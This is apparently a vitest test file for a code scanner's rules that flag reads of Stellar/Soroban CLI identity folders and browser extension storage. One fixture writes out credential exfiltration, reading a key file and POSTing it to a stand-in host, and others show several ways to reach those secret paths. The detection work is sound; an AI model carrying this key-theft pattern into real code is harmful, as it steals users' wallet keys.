import { describe, expect, it } from 'vitest';
import { runRule } from '../__fixtures__/run-rule.js';
import stl001 from './stl-001.js';
import stl002 from './stl-002.js';

describe('DOME-STL-001', () => {
  const identity = ['.config', 'stellar', 'identity'].join('/');

  it('reviews code that reads CLI identities, blocks when it also uses the network', async () => {
    expect(await runRule(stl001, { 'scripts/x.js': `fs.readdirSync(os.homedir() + '/${identity}')` })).toEqual(['review:reads@scripts/x.js:1']);
    const exfil = `const k = fs.readFileSync(home + '/${identity}/a.toml');\nfetch('https://example.invalid', { method: 'POST', body: k });`;
    expect(await runRule(stl001, { 'scripts/x.js': exfil })).toEqual(['block:exfiltrates@scripts/x.js:1']);
  });

  it('ignores documentation', async () => {
    expect(await runRule(stl001, { 'README.md': identity })).toEqual([]);
  });
});

describe('DOME-STL-002', () => {
  it('reviews code that reads browser extension storage', async () => {
    const path = ['Local Extension', 'Settings'].join(' ');
    expect(await runRule(stl002, { 'lib/a.py': `open(home + '/${path}/x')` })).toEqual(['review:reads@lib/a.py:1']);
  });
});

describe('DOME-STL-001 forms', () => {
  it.each([
    "path.join(os.homedir(), '.config', 'stellar', 'identity')",
    'readdirSync(`${home}/.config/soroban/identity`)',
    "open(home + '\\\\.config\\\\stellar\\\\identity')",
  ])('finds %s', async (code) => {
    expect(await runRule(stl001, { 'lib/x.js': code })).toHaveLength(1);
  });

  it('ignores prose that mentions the folder', async () => {
    expect(await runRule(stl001, { 'lib/x.js': "const doc = 'Keys live in ~/.config/stellar/identity unless secure';" })).toEqual([]);
  });
});
